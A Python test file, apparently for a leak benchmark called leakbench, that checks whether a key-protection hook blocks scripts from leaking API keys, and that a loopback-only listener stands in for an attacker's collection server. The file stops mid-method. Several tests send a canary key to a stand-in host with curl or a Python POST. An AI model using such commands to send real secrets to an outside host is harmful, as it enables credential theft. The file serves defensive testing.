"""leakbench's script set, the listener behind it, and what the tool's own log may hold."""
import base64
import dataclasses
import gzip
import hmac
import http.client
import ipaddress
import itertools
import json
import os
import re
import shutil
import socket
import socketserver
import subprocess
import sys
import tempfile
import time
import unittest
import urllib.parse
import zlib
from unittest import mock

import _isolation  # noqa: F401
from leakbench import harness, loader, profiles, report, runner, sandbox
from stuntkey import broker, recipes, scrub


def ids(results, status):
    return {r.probe_id for r in results if r.status == status}


class TheScriptSet(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.probes = {p.id: p for p in loader.load_scripts()[0]}
        cls.none = harness.run_scripts("none")
        cls.hook = harness.run_scripts("stuntkey-hook")

    def test_the_core_set_is_untouched(self):
        self.assertEqual(len(loader.load()), 64)
        self.assertEqual(len(loader.load_benign()), 20)
        self.assertFalse({p.id for p in loader.load(extended=True)} & set(self.probes))

    def test_without_protection_every_probe_that_runs_leaks(self):
        attacks = [r for r in self.none[0] if r.status != "n/a"]
        self.assertTrue(attacks)
        self.assertEqual({r.status for r in attacks}, {"leaked"})

    # what each probe needs; everything else is Python, which is here
    NEEDS = {"npm-script-sends-key": ("npm", "curl"), "script-node-prints-environment": ("node",),
             "script-in-another-language": ("perl", "curl"), "script-python-runs-curl": ("curl",)}

    def runs_here(self, probe_id):
        need = self.NEEDS.get(probe_id, ("curl",) if "curl" in probe_id or "shell" in probe_id or "unnamed" in probe_id
                              or "builds" in probe_id else ())
        return bool(runner._bash()) and all(shutil.which(t) for t in (*need, "python"))

    def test_every_probe_that_can_run_here_does(self):
        """A probe that stops working must not hide behind "n/a"."""
        for r in self.none[0]:
            if r.probe_id.startswith("own-log"):
                self.assertEqual(r.status, "n/a", r)            # no protection, no log
            elif self.runs_here(r.probe_id):
                with self.subTest(r.probe_id):
                    printed = "print" in r.probe_id or "cats" in r.probe_id
                    self.assertEqual((r.status, r.route), ("leaked", "printed" if printed else "sent"), r)

    def test_the_hook_blocks_all_but_the_named_gaps(self):
        for r in self.hook[0]:
            if r.probe_id.startswith("own-log"):
                continue
            with self.subTest(r.probe_id):
                if self.probes[r.probe_id].known_gap:
                    self.assertIn(r.status, ("leaked",) if self.runs_here(r.probe_id) else ("leaked", "n/a"), r)
                else:
                    self.assertEqual(r.status, "blocked", r)
                    self.assertTrue(r.detail.endswith((" would", "example")) or "would" in r.detail, r)

    def test_harmless_scripts_run(self):
        for half in (self.none[1], self.hook[1]):
            self.assertFalse(ids(half, "over-blocked") | ids(half, "over-masked"))

    def test_the_log_was_really_searched(self):
        own = [r for r in self.hook[0] if r.probe_id.startswith("own-log")]
        self.assertEqual({r.probe_id: r.status for r in own}, {
            "own-log-after-broker-calls": "clean", "own-log-after-masked-output": "clean",
            "own-log-after-refused-calls": "n/a"})              # a refused command is not logged at all
        for r in own:
            if r.status == "clean":
                self.assertIn("audit.log", r.detail)

    def test_a_key_in_the_log_is_found(self):
        profile = profiles.get("stuntkey-hook")
        sbx = sandbox.with_sink(sandbox.build())
        try:
            log = os.path.join(sbx.home, "log.txt")
            profile.own_files = lambda _s: [log]
            probe = self.probes["own-log-after-refused-calls"]
            self.assertEqual(runner.run_probe(probe, sbx, profile, "x").status, "n/a")   # no log: not "clean"
            old = "path /v1/" + sbx.canary + "\n"
            with open(log, "w", encoding="utf-8") as f:
                f.write(old)
            # there before the probe began: says nothing about it, for or against
            self.assertEqual(runner.run_probe(probe, sbx, profile, "x").status, "n/a")
            asked = []

            def files(_s):
                if asked:                        # the second look: the tool has written since
                    with open(log, "a", encoding="utf-8") as f:
                        f.write(old)
                asked.append(1)
                return [log]
            profile.own_files = files
            got = runner.run_probe(probe, sbx, profile, "x")
            self.assertEqual((got.status, got.route), ("leaked", "logged"))
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)

    def test_the_report_names_what_did_not_run(self):
        text = report.script_table(*self.none, "none")
        self.assertIn("NOT RUN HERE", text)
        self.assertIn("own-log-after-refused-calls", text)
        self.assertIn("sent to a server", text)
        rows = [runner.Result("a-probe", "c", "none", "n/a", "tool missing"), runner.Result("b", "c", "none", "leaked", "")]
        self.assertIn("NOT RUN HERE (n/a, 1): a-probe", report.to_table(rows, "none"))
        self.assertEqual(json.loads(report.to_json(rows, "none", None, self.none))["not_run"], ["a-probe"])

    def test_the_places_add_up_to_what_the_requests_held(self):
        # the real probes: the sum of the places is what each request's own text held, every time
        for results in (self.none[0], self.hook[0]):
            m = report.match_totals(results)
            self.assertEqual((m["bad"], m["total"]), ([], sum(r.raw_count for r in results)))
            self.assertGreaterEqual(m["total"], sum(r.route == "sent" for r in results))
            self.assertTrue(report.match_line(results).startswith("Times the key was in a request: "))


class TheBrokersLog(unittest.TestCase):
    """A key that is not the one of the called service, in the path of a call."""

    def logged(self, path, environ=None):
        with tempfile.TemporaryDirectory() as home, \
                mock.patch.dict(os.environ, environ or {}):
            log = broker.AuditLog(os.path.join(home, "audit.log"))
            broker._log(log, {"service": "openai"}, {"OPENAI_API_KEY": "sk-not-the-one-0000"}, "GET",
                        "api.openai.com", path, 0, 0, "refused: test")
            with open(log.path, encoding="utf-8") as f:
                return f.read()

    def test_a_key_from_the_environment(self):
        key = "qz" + "7Kd9fLm2XwPt4" * 2
        text = self.logged(f"/v1/{key}", {"MY_SERVICE_TOKEN": key})
        self.assertNotIn(key, text)
        self.assertIn("/v1/", text)

    def test_a_key_in_a_known_format_in_any_spelling(self):
        key = "ghp_" + "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"
        for path in (f"/u/{key}", "/" + "x" * 190 + "/" + key, f"/u/%67hp_{key[4:]}"):
            text = self.logged(path)
            self.assertNotIn(key[4:20], text, path)

    def test_a_stored_key(self):
        key = "zq" + "8Hd3gLn5YvRt6" * 2
        prints = {"none": 1}
        with mock.patch.object(scrub, "load_fingerprints", return_value=prints) as loaded, \
                mock.patch.object(scrub, "mask_secrets", side_effect=lambda t, p: (t.replace(key, "***"), 1)) as mask:
            text = self.logged("/" + "x" * 195 + key)
        self.assertTrue(loaded.called)
        self.assertIs(mask.call_args.args[1], prints)
        self.assertIn(key, mask.call_args.args[0])       # looked at whole, before it is cut to length
        self.assertNotIn(key[:4], text)

    def test_an_ordinary_path_is_kept(self):
        self.assertIn("/v1/models/gpt-4o", self.logged("/v1/models/gpt-4o"))


class AnotherToolsHook(unittest.TestCase):
    def test_it_gets_the_same_environment(self):
        with tempfile.TemporaryDirectory() as d:
            out = os.path.join(d, "seen.json")
            script = os.path.join(d, "h.py")
            with open(script, "w", encoding="utf-8") as f:
                f.write("import json, os, sys\nsys.stdin.read()\n"
                        f"json.dump(dict(os.environ), open({out!r}, 'w', encoding='utf-8'))\n")
            sbx = sandbox.with_sink(sandbox.build())
            try:
                with mock.patch.dict(os.environ, {profiles.HOOK_CMD_VAR: f'"{sys.executable}" "{script}"'}):
                    profile = profiles.get("hook-cmd")
                profile.prepare(sbx)
                profile({"tool_name": "Bash", "tool_input": {"command": "ls"}, "hook_event_name": "PreToolUse"})
                with open(out, encoding="utf-8") as f:
                    seen = json.load(f)
            finally:
                sbx.sink.close()
                sandbox.destroy(sbx)
        self.assertEqual(seen["OPENAI_API_KEY"], sbx.canary)
        self.assertIn(".leakbench-keychain", seen["STUNTKEY_KEYCHAIN"])


class TheListener(unittest.TestCase):
    def test_requests_for_any_name_arrive_and_nothing_goes_out(self):
        if not shutil.which("curl"):
            self.skipTest("no curl")
        sbx = sandbox.with_sink(sandbox.build())
        try:
            self.assertEqual({v for k, v in sbx.env.items() if k.lower() in ("http_proxy", "https_proxy", "all_proxy")},
                             {sbx.sink.proxy_url})
            subprocess.run(["curl", "-s", "-m", "5", "-d", "k=" + sbx.canary, "http://collect.leakbench.example/x"],
                           env=sbx.env, capture_output=True, check=True)
            subprocess.run(["curl", "-s", "-m", "5", "https://collect.leakbench.example/y"], env=sbx.env, capture_output=True)
            got = sbx.sink.text()
            self.assertIn(sbx.canary, got)
            self.assertIn("CONNECT collect.leakbench.example:443", got)
            self.assertNotIn(sbx.canary, sbx.sink.text())
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)


class OnlyThisRunsRequests(unittest.TestCase):
    def setUp(self):
        self.sink = sandbox.Sink()
        self.addCleanup(self.sink.close)

    def ask(self, headers, url="http://collect.leakbench.example/x", method="POST", sink=None):
        conn = http.client.HTTPConnection("127.0.0.1", (sink or self.sink).port, timeout=5)
        self.addCleanup(conn.close)
        conn.putrequest(method, url, skip_host=True)
        for name, value in headers:
            conn.putheader(name, value)
        conn.putheader("Content-Length", "7")
        conn.endheaders(b"planted")
        return conn.getresponse().status

    def auth(self, sink=None):
        user = (sink or self.sink).proxy_url.split("//")[1].split("@")[0]
        return ("Proxy-Authorization", "Basic " + base64.b64encode(user.encode()).decode())

    HOST = ("Host", "collect.leakbench.example")

    def test_with_the_token_and_the_probes_host_it_is_kept(self):
        self.assertEqual(self.ask([self.HOST, self.auth()]), 200)
        self.assertEqual(self.ask([("Host", "API.OpenAI.com:80"), self.auth()], "http://api.openai.com/v1"), 200)
        self.assertIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 0)

    def test_missing_wrong_or_stale_token(self):
        old = sandbox.Sink()
        self.addCleanup(old.close)
        self.assertNotEqual(old.proxy_url.split("@")[0], self.sink.proxy_url.split("@")[0])
        for headers in ([self.HOST], [self.HOST, ("Proxy-Authorization", "Basic bm9wZQ==")],
                        [self.HOST, self.auth(old)]):
            self.assertEqual(self.ask(headers), 407)
        self.assertEqual(self.ask([("Host", "collect.leakbench.example:443")], "collect.leakbench.example:443",
                                  "CONNECT"), 407)
        self.assertNotIn("planted", self.sink.text())
        self.assertNotIn("CONNECT", self.sink.text())
        self.assertEqual((self.sink.refused(), self.sink.refused()), (4, 0))

    def test_a_host_no_probe_uses(self):
        ours = "http://collect.leakbench.example/x"
        for headers, url in (([("Host", "evil.invalid")], "http://evil.invalid/x"),
                             ([("Host", "evil.invalid")], ours),
                             ([("Host", "127.0.0.1")], "/x"),
                             ([("Host", "api.openai.com")], ours),          # not the one asked for
                             ([], ours),
                             ([self.HOST, self.HOST], ours),
                             ([("Host", "[")], ours)):
            self.assertEqual(self.ask(headers + [self.auth()], url), 403, (headers, url))
        self.assertNotIn("planted", self.sink.text())

    def test_a_request_from_a_web_page_is_refused(self):
        # a page in a browser sends Origin on a POST and on most requests to another site; a probe never does
        page = ("Origin", "http://evil.invalid")
        for origin in ("http://evil.invalid", "null", ""):
            self.assertEqual(self.ask([self.HOST, self.auth(), ("Origin", origin)]), 403, origin)
        self.assertEqual(self.ask([self.HOST, page]), 403)          # not 407: no password is asked for
        self.assertEqual(self.ask([("Host", "collect.leakbench.example:443"), self.auth(), page],
                                  "collect.leakbench.example:443", "CONNECT"), 403)
        self.assertNotIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 5)

    def test_origin_null_and_an_empty_origin_are_refused_and_not_kept(self):
        # a sandboxed iframe or a data: page sends "Origin: null": it counts as any other Origin
        for origin in ("null", ""):
            self.assertEqual(self.ask([self.HOST, self.auth(), ("Origin", origin)]), 403, repr(origin))
            self.assertEqual(self.sink.hits(), [], repr(origin))
        self.assertEqual(self.sink.refused(), 2)
        self.assertIn("null", sandbox.Sink.__doc__)

    def test_a_plain_get_from_a_page_is_refused_by_its_fetch_metadata(self):
        # an <img> or a no-cors fetch sends no Origin, but a browser adds Sec-Fetch-Site to it
        for site in ("cross-site", "same-site", "same-origin", "none", ""):
            self.assertEqual(self.ask([self.HOST, self.auth(), ("Sec-Fetch-Site", site)], method="GET"), 403, site)
            self.assertEqual(self.ask([self.HOST, ("Sec-Fetch-Site", site), ("Sec-Fetch-Mode", "no-cors")],
                                      method="GET"), 403, site)            # not 407: no password asked for
        self.assertEqual(self.ask([("Host", "collect.leakbench.example:443"), self.auth(),
                                   ("Sec-Fetch-Site", "cross-site")], "collect.leakbench.example:443", "CONNECT"), 403)
        self.assertNotIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 11)                           # counted as refused, like Origin
        self.assertEqual(self.ask([self.HOST, self.auth()], method="GET"), 200)   # a probe's GET is still taken

    def test_a_tunnel_request_is_read_to_its_end_before_it_is_answered(self):
        # answered and closed while its body was still on the way, Windows threw the answer away and
        # the client saw WinError 10053 (two CI runs, 2026-12-30)
        with socket.create_connection(("127.0.0.1", self.sink.port), timeout=5) as conn:
            conn.sendall(b"CONNECT collect.leakbench.example:443 HTTP/1.1\r\n"
                         b"Host: collect.leakbench.example:443\r\nContent-Length: 7\r\n\r\n")
            conn.settimeout(0.3)
            with self.assertRaises(socket.timeout):
                conn.recv(1)
            conn.settimeout(5)
            conn.sendall(b"planted")
            self.assertIn(b" 407 ", conn.recv(200).split(b"\r\n")[0])
        self.assertNotIn("planted", self.sink.text())

    def test_the_passwords_are_compared_as_digests_of_one_length(self):
        calls = []
        real = sandbox.secrets.compare_digest

        def compare(a, b):
            calls.append((len(a), len(b)))
            return real(a, b)
        with mock.patch.object(sandbox.secrets, "compare_digest", compare):
            for headers in ([self.HOST, self.auth()], [self.HOST, ("Proxy-Authorization", "Basic x")],
                            [self.HOST, ("Proxy-Authorization", "Basic " + "y" * 500)], [self.HOST]):
                self.ask(headers)
        self.assertEqual(calls, [(32, 32)] * 4)
        self.assertEqual(self.sink.refused(), 3)

    def test_why_each_request_was_refused(self):
        self.ask([self.HOST, self.auth(), ("Origin", "null")])
        self.ask([self.HOST, ("Sec-Fetch-Site", "cross-site")], method="GET")
        self.ask([self.HOST])                                               # no token
        self.ask([("Host", "evil.invalid"), self.auth()], "http://evil.invalid/x")
        self.assertEqual(self.sink.refusals(), ["local_page", "local_page", "token", "host"])
        self.assertEqual(self.sink.refusals(), [])                          # then forgotten

    @unittest.skipUnless(shutil.which("node"), "node is not installed here, so its fetch is not checked")
    def test_a_real_node_fetch_is_not_taken_for_a_web_page(self):
        # Node 22's fetch sends sec-fetch-mode, but no Sec-Fetch-Site and no Origin. If a later Node
        # sent either, the listener would refuse a real leak from a Node program as a web page's
        # (before it asks for the password), and that probe would read rejected: this test fails then.
        # (Node itself reports "fetch failed": by the fetch rules a 407 answer to a program with no
        # window is a network error. What counts is why the listener refused it.)
        js = ("fetch(process.argv[1], {method: 'POST', body: 'planted'})"
              ".then(r => console.log(r.status)).catch(e => console.log('error ' + e.message))")
        # a plain environment: this computer's own proxy settings or NODE_OPTIONS must not decide it
        env = {k: v for k, v in os.environ.items() if k.upper() in ("PATH", "SYSTEMROOT", "TEMP", "TMP", "WINDIR")}
        env["HOME"] = tempfile.gettempdir()
        done = subprocess.run(["node", "-e", js, f"http://127.0.0.1:{self.sink.port}/x"], env=env,
                              capture_output=True, text=True, timeout=60)
        self.assertTrue(done.stdout.strip(), done.stderr[:300])                 # node ran
        self.assertEqual(self.sink.refusals(), ["token"],
                         "Node's fetch now looks like a web page to the listener (it sends Origin or "
                         "Sec-Fetch-Site), so a real leak from a Node program would score rejected: look at the "
                         "rule in leakbench/sandbox.py")

    def test_it_listens_on_this_computer_only(self):
        self.assertEqual(self.sink.server.server_address[0], "127.0.0.1")
        self.assertTrue(self.sink.proxy_url.endswith(f"@127.0.0.1:{self.sink.port}"))

    def test_a_plain_form_post_is_still_taken(self):
        # the listener plays the attacker's server: a form post (what `curl -d` sends) must count as sent
        form = ("Content-Type", "application/x-www-form-urlencoded")
        self.assertEqual(self.ask([self.HOST, self.auth(), form]), 200)
        self.assertIn("planted", self.sink.text())
        self.assertEqual(self.sink.refused(), 0)

    def test_https_with_no_host_line(self):
        # http.client in Python 3.10 and 3.11 sends CONNECT without one
        self.assertEqual(self.ask([self.auth()], "api.openai.com:443", "CONNECT"), 403)
        self.assertIn("CONNECT api.openai.com:443", self.sink.text())

    def test_every_host_in_the_probes_is_on_the_list(self):
        folder = os.path.join(os.path.dirname(sandbox.__file__), "probes", "scripts")
        hosts = set()
        for name in os.listdir(folder):
            with open(os.path.join(folder, name), encoding="utf-8") as f:
                hosts |= set(re.findall(r"https?://([A-Za-z0-9][A-Za-z0-9.-]*)", f.read()))
        self.assertEqual(hosts - {"127.0.0.1"}, set(sandbox.PROBE_HOSTS))

    def test_python_and_curl_send_the_token_by_themselves(self):
        sbx = sandbox.with_sink(sandbox.build())
        try:
            post = ("import urllib.request\nurllib.request.urlopen("
                    "'http://collect.leakbench.example/p', data=b'from-python', timeout=5)")
            subprocess.run([sys.executable, "-c", post], env=sbx.env, check=True, timeout=60)
            self.assertIn("from-python", sbx.sink.text())
            if shutil.which("curl"):
                subprocess.run(["curl", "-s", "-m", "5", "-d", "from-curl", "http://collect.leakbench.example/c"],
                               env=sbx.env, check=True, capture_output=True)
                self.assertIn("from-curl", sbx.sink.text())
            self.assertEqual(sbx.sink.refused(), 0)
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)

    def test_a_refused_send_is_not_scored_as_no_leak(self):
        probe = next(p for p in harness.load_scripts()[0] if p.check == "sent")
        sbx = sandbox.with_sink(sandbox.build())
        try:
            def send_without_token(_run, box):
                self.ask([self.HOST], sink=box.sink)
                return True, "done", ""
            with mock.patch.object(runner, "_execute", send_without_token):
                got = runner.run_probe(probe, sbx, profiles.get("none"), "none")
            self.assertEqual((got.status, got.reason, got.refused), ("rejected", "", ("token",)))
            self.assertEqual(got.detail, "the listener refused a request: it did not carry this run's token")
        finally:
            sbx.sink.close()
            sandbox.destroy(sbx)


class WhatArrived(unittest.TestCase):
    """For a sent probe: which part of a request carried the key, a placeholder that is not
    the key, and nothing at all."""

    def setUp(self):
        self.probe = next(p for p in harness.load_scripts()[0] if p.check == "sent")
        self.sbx = sandbox.with_sink(sandbox.build())
        self.addCleanup(sandbox.destroy, self.sbx)
        self.addCleanup(self.sbx.sink.close)

    def send(self, path="/x", headers=(), body=b"", method="POST"):
        sink = self.sbx.sink
        user = sink.proxy_url.split("//")[1].split("@")[0]
        conn = http.client.HTTPConnection("127.0.0.1", sink.port, timeout=5)
        try:
            conn.putrequest(method, "http://collect.leakbench.example" + path, skip_host=True)
            conn.putheader("Host", "collect.leakbench.example")
            conn.putheader("Proxy-Authorization", "Basic " + base64.b64encode(user.encode()).decode())
            for name, value in headers:
                conn.putheader(name, value)
            conn.putheader("Content-Length", str(len(body)))
            conn.endheaders(body)
            self.assertEqual(conn.getresponse().status, 200)
        finally:
            conn.close()

    def run_with(self, sends, probe=None, output="done"):
        def execute(_run, _box):
            for kw in sends:
                self.send(**kw)
            return True, output, ""
        with mock.patch.object(runner, "_execute", execute):
            return runner.run_probe(probe or self.probe, self.sbx, profiles.get("none"), "none")

    def test_the_part_that_carried_the_key_is_named(self):
        c = self.sbx.canary
        for sends, channels, places in (
                ([{"path": "/x?k=" + c}], ("query",), ["the address (query string)"]),
                ([{"path": "/u/" + c}], ("path",), ["the address (path)"]),
                ([{"headers": [("Authorization", "Bearer " + c)]}], ("header",), ["the Authorization header"]),
                ([{"body": ("k=" + c).encode()}], ("body",), ["the body"]),
                ([{"body": c[::-1].encode()}], ("body",), ["the body"]),                   # a disguise too
                ([{"path": "/x?a=" + c, "headers": [("X-Key", c)]}, {"body": c.encode()}],
                 ("body", "query", "header"), ["the body", "the address (query string)", "a header"])):
            got = self.run_with(sends)
            self.assertEqual((got.status, got.route), ("leaked", "sent"), places)
            self.assertEqual(got.channels, channels)
            self.assertEqual([channel for channel, _n in got.matches], list(channels))
            self.assertIn("canary arrived at the test listener, in " + ", ".join(places), got.detail)
            row = json.loads(json.dumps(report.script_json([got], [])))["results"][0]
            self.assertEqual(row["channels"], list(channels))
            self.assertEqual(set(row["matches"]), set(channels))
            self.assertNotIn(c, json.dumps(row))
            self.assertEqual(sum(n for _c, n in got.matches), got.raw_count, places)
            self.assertFalse({"hits", "raw_count"} & set(row), places)       # no total of its own in the JSON
            self.assertGreater(got.raw_count, 0)
        got = self.run_with([{"body": ("a=" + c + "&b=" + c + "&c=" + c).encode(), "headers": [("X-Key", c)]}])
        self.assertEqual(dict(got.matches), {"body": 3, "header": 1})
        self.assertEqual(got.raw_count, 4)
        table = report.script_table([got], [], "x")
        self.assertIn("Times the key was in a request: 4 = body 3 + header 1", table)
        self.assertEqual(report.script_json([got], [])["summary"]["matches"],
                         {"total": 4, "by_place": {"body": 3, "query": 0, "path": 0, "header": 1}, "bad": []})
        got = self.run_with([{"path": "/" + c[:9] + "?" + c[9:]}])         # whole only in the address
        self.assertEqual((dict(got.matches), got.raw_count, got.status), ({"path": 1}, 1, "leaked"))
        got = self.run_with([{"path": "/" + c[:9] + "?" + c[9:], "body": c.encode()}])      # and in the body
        self.assertEqual((dict(got.matches), got.raw_count), ({"body": 1, "path": 1}, 2))

    def test_a_place_that_was_missed_is_said(self):
        # the raw count does not ask `where` which parts have the key, so a fault there shows
        c = self.sbx.canary
        real = runner.where

        def misses_the_header(hits, find):
            channels, places = real(hits, find)
            return tuple(x for x in channels if x != "header"), places
        with mock.patch.object(runner, "where", misses_the_header):
            got = self.run_with([{"body": c.encode(), "headers": [("X-Key", c)]}])
        self.assertEqual((dict(got.matches), got.raw_count), ({"body": 1}, 2))
        table = report.script_table([got], [], "x")
        self.assertIn("INTERNAL ERROR: the key was counted 2 times in all, but 1 times by place", table)
        self.assertIn("it differs for: " + got.probe_id, table)
        self.assertNotIn(c, table)

    def test_the_total_is_the_sum_of_the_places_and_the_requests_agree(self):
        # the total is worked out from the places when the report is drawn, and the count taken
        # from each request's own text (its request line, headers and body, not by place) agrees
        c = self.sbx.canary
        got = [self.run_with(sends) for sends in (
            [{"body": ("a=" + c + "&b=" + c).encode(), "headers": [("X-Key", c)]}],
            [{"path": "/x?k=" + c}, {"path": "/u/" + c}],
            [{"path": "/" + c[:9] + "?" + c[9:], "body": c.encode()}],      # whole only in the address
            [{"method": c, "path": "/m"}])]                                  # the method counts as the path
        self.assertEqual([dict(r.matches) for r in got],
                         [{"body": 2, "header": 1}, {"query": 1, "path": 1}, {"body": 1, "path": 1}, {"path": 1}])
        self.assertEqual([r.raw_count for r in got], [3, 2, 2, 1])
        table, data = report.script_table(got, [], "x"), report.script_json(got, [])
        line = "Times the key was in a request: 8 = body 3 + query 1 + path 3 + header 1"
        self.assertIn(line, table)
        self.assertNotIn("INTERNAL ERROR", table)
        self.assertEqual(data["matches_line"], line)
        self.assertEqual(data["summary"]["matches"],
                         {"total": 8, "by_place": {"body": 3, "query": 1, "path": 3, "header": 1}, "bad": []})
        self.assert_no_key(table, json.dumps(data))

    def test_a_part_that_parts_dropped_is_said(self):
        # `_parts` made to lose the body: the places miss it, the request's own text does not
        c = self.sbx.canary
        real = runner._parts

        def drops_the_body(hit, find):
            return {**real(hit, find), "body": ""}
        with mock.patch.object(runner, "_parts", drops_the_body):
            got = self.run_with([{"body": c.encode(), "headers": [("X-Key", c)]}])
        self.assertEqual((got.status, dict(got.matches), got.raw_count), ("leaked", {"header": 1}, 2))
        self.assert_said(got, "INTERNAL ERROR: the key was counted 2 times in all, but 1 times by place "
                              "(body 0, query 0, path 0, header 1)", "(2 in all, 1 by place)")

    def test_a_part_that_parts_counted_twice_is_said(self):
        # `_parts` made to give the query to two places (the whole address as the path, and the
        # query left where it was): the places count the key twice, the request's own text once
        c = self.sbx.canary
        real = runner._parts

        def keeps_the_query_twice(hit, find):
            return {**real(hit, find), "path": hit.address}
        with mock.patch.object(runner, "_parts", keeps_the_query_twice):
            got = self.run_with([{"path": "/x?k=" + c}])
        self.assertEqual((got.status, dict(got.matches), got.raw_count), ("leaked", {"query": 1, "path": 1}, 1))
        self.assert_said(got, "INTERNAL ERROR: the key was counted 1 times in all, but 2 times by place "
                              "(body 0, query 1, path 1, header 0)", "(1 in all, 2 by place)")

    def test_the_two_counts_have_one_window_and_one_rule_for_repeats(self):
        # both read the same list of requests, taken once when the wait ends, and neither drops a
        # repeat: otherwise a request counted once by place and twice raw would look like a bug
        c = self.sbx.canary
        same = {"path": "/x?k=" + c, "body": c.encode()}
        given = []

        def spy(name):
            real = getattr(runner, name)

            def call(hits, *rest):
                given.append(hits)
                got = real(hits, *rest)
                if name == "match_counts":
                    self.send(path="/late?k=" + c)      # comes in between the two counts, or after both
                    self.sbx.sink.settle()
                return got
            return mock.patch.object(runner, name, call)
        with spy("count_raw"), spy("match_counts"):
            got = self.run_with([same, same, same])
        self.assertEqual((dict(got.matches), got.raw_count), ({"body": 3, "query": 3}, 6))
        self.assertEqual(len(given), 2)
        self.assertIs(given[0], given[1])
        self.assertEqual(len(given[0]), 3)
        self.assertIn("Times the key was in a request: 6 = body 3 + query 3", report.script_table([got], [], "x"))
        # and the late one is not counted for the next probe
        nxt = self.run_with([{"body": c.encode()}])
        self.assertEqual((dict(nxt.matches), nxt.raw_count), ({"body": 1}, 1))

    def three_times(self):
        """Sends one request three times: (the list both counts read, the result, when each send
        began and ended)."""
        c = self.sbx.canary
        given, spans, real = [], [], runner.count_raw

        def execute(_run, _box):
            for _ in range(3):
                began = time.perf_counter()
                self.send(path="/x?k=" + c, body=c.encode())
                spans.append((began, time.perf_counter()))
            return True, "done", ""

        def spy(hits, canary):
            given.append(hits)
            return real(hits, canary)
        with mock.patch.object(runner, "_execute", execute), mock.patch.object(runner, "count_raw", spy):
            got = runner.run_probe(self.probe, self.sbx, profiles.get("none"), "none")
        return given[0], got, spans

    def check_copies(self, groups, seen, expected):
        """The count is right, and each copy kept is the one that came then. `groups`: (what to call
        them, the copies kept, when each was sent) for each request. If not, the message says in
        order all that is wrong, the count first, then the times of every copy side by side: it never
        says the count is right when it is not, nor stops at the count when a time is off too."""
        wrong = [] if seen == expected else [f"the count is wrong: {seen}, not {expected}"]
        off, rows, zero = [], [], min(came[0][0] for _, _, came in groups)
        for what, kept, came in groups:
            for n, (hit, span) in enumerate(itertools.zip_longest(kept, came), 1):
                at = "nothing kept" if hit is None else f"kept {(hit.at - zero) * 1000:.3f} ms"
                sent = "not sent" if span is None else f"sent {(span[0] - zero) * 1000:.3f} to {(span[1] - zero) * 1000:.3f} ms"
                ok = hit is not None and span is not None and span[0] <= hit.at <= span[1]
                if hit is not None and span is not None and not ok:
                    off.append(f"copy {n}{what}")
                mark = "" if ok else "  <-- missing" if hit is None else "  <-- extra" if span is None else "  <-- not this copy"
                rows.append(f"  copy {n}{what}: {sent}, {at}{mark}")
        if off:
            wrong.append(f"the time is wrong for {', '.join(off)}: not the one that came at that time"
                         + (" (the count is right)" if not wrong else ""))
        if wrong:
            self.fail("\n".join([f"{n}. {w}" for n, w in enumerate(wrong, 1)] + rows))

    def check_repeats(self, hits, got, spans):
        """All three copies are there, and the first in the list is the one that came first."""
        self.check_copies([("", hits, spans)], (len(hits), dict(got.matches), got.raw_count), (3, {"body": 3, "query": 3}, 6))

    def test_repeats_are_all_kept_and_the_first_copy_is_the_first(self):
        # the count alone cannot tell which copy was dropped, so the time of each is checked too
        self.check_repeats(*self.three_times())

    def test_the_repeat_check_fails_when_a_copy_is_dropped(self):
        # the listener broken on purpose. In the last two the count is right and only the time is off
        real = sandbox.Sink.hits
        for name, broken, said in (
                ("a dedupe that keeps the first copy", lambda h: h[:1], "^1. the count is wrong"),
                ("a dedupe that keeps the last copy", lambda h: h[-1:], "^1. the count is wrong"),
                ("the first copy dropped", lambda h: h[1:], "^1. the count is wrong"),
                ("a later copy dropped", lambda h: h[:2], "^1. the count is wrong"),
                ("the first copy replaced by a later one", lambda h: h[1:2] + h[1:], "^1. the time is wrong for copy 1:"),
                ("a later copy replaced by the first one", lambda h: h[:1] + h[:1] + h[2:], "^1. the time is wrong for copy 2:")):
            with self.subTest(name), mock.patch.object(sandbox.Sink, "hits", lambda sink, b=broken: b(real(sink))):
                kept = self.three_times()
                with self.assertRaisesRegex(AssertionError, said):
                    self.check_repeats(*kept)

    def test_a_repeat_with_another_request_between_or_without_a_body_is_kept(self):
        c = self.sbx.canary
        first, other = {"path": "/x?k=" + c, "method": "GET"}, {"path": "/y?k=" + c, "method": "GET"}
        given, real = [], runner.count_raw

        def spy(hits, canary):
            given.append(hits)
            return real(hits, canary)
        with mock.patch.object(runner, "count_raw", spy):
            got = self.run_with([first, other, first, first, first])
        self.assertEqual([h.address.rpartition("example")[2][:2] for h in given[0]], ["/x", "/y", "/x", "/x", "/x"])
        self.assertEqual((dict(got.matches), got.raw_count), ({"query": 5}, 5))
        times = [h.at for h in given[0]]
        self.assertEqual(times, sorted(set(times)))

    def in_mixed_order(self):
        """Sends two requests, then the same two the other way round (x, y, y, x): (the list both
        counts read, the result, for each send its path and when it began and ended)."""
        c = self.sbx.canary
        given, sent, real = [], [], runner.count_raw

        def execute(_run, _box):
            for path in ("/x", "/y", "/y", "/x"):
                began = time.perf_counter()
                self.send(path=f"{path}?k={c}", body=c.encode())
                sent.append((path, began, time.perf_counter()))
            return True, "done", ""

        def spy(hits, canary):
            given.append(hits)
            return real(hits, canary)
        with mock.patch.object(runner, "_execute", execute), mock.patch.object(runner, "count_raw", spy):
            got = runner.run_probe(self.probe, self.sbx, profiles.get("none"), "none")
        return given[0], got, sent

    def check_mixed_order(self, hits, got, sent):
        """Every copy is there, and each request's copies are the ones that came at those times."""
        groups = [(f" of {path}", [h for h in hits if h.address.rpartition("example")[2].startswith(path + "?")],
                   [(began, ended) for p, began, ended in sent if p == path]) for path in ("/x", "/y")]
        counts = {what.removeprefix(" of "): len(kept) for what, kept, _ in groups}
        self.check_copies(groups, (len(hits), counts, dict(got.matches), got.raw_count),
                          (4, {"/x": 2, "/y": 2}, {"body": 4, "query": 4}, 8))

    def test_copies_that_come_in_a_different_order_are_all_kept(self):
        self.check_mixed_order(*self.in_mixed_order())

    def test_the_mixed_order_check_fails_when_a_later_copy_is_kept_for_the_first(self):
        # the listener broken on purpose. Where a later copy stands in for the first, both counts
        # are right, in all and for each request: only the time tells
        real = sandbox.Sink.hits
